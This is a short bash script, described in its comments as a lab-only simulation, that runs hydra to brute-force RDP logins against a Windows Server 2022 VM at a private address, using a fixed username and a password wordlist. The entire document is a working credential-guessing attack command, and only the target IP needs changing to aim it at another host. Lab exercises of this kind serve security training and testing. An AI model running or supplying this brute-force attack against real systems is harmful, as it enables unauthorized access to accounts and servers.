#!/bin/bash

# Controlled RDP brute-force simulation for lab environment only.
# Target: Windows Server 2022 VM
# Attacker: Kali Linux VM

TARGET_IP="192.168.122.114"
USERNAME="TranDuc"
WORDLIST="pass.txt"

hydra -l "$USERNAME" -P "$WORDLIST" rdp://"$TARGET_IP" -t 1 -w 5 -V
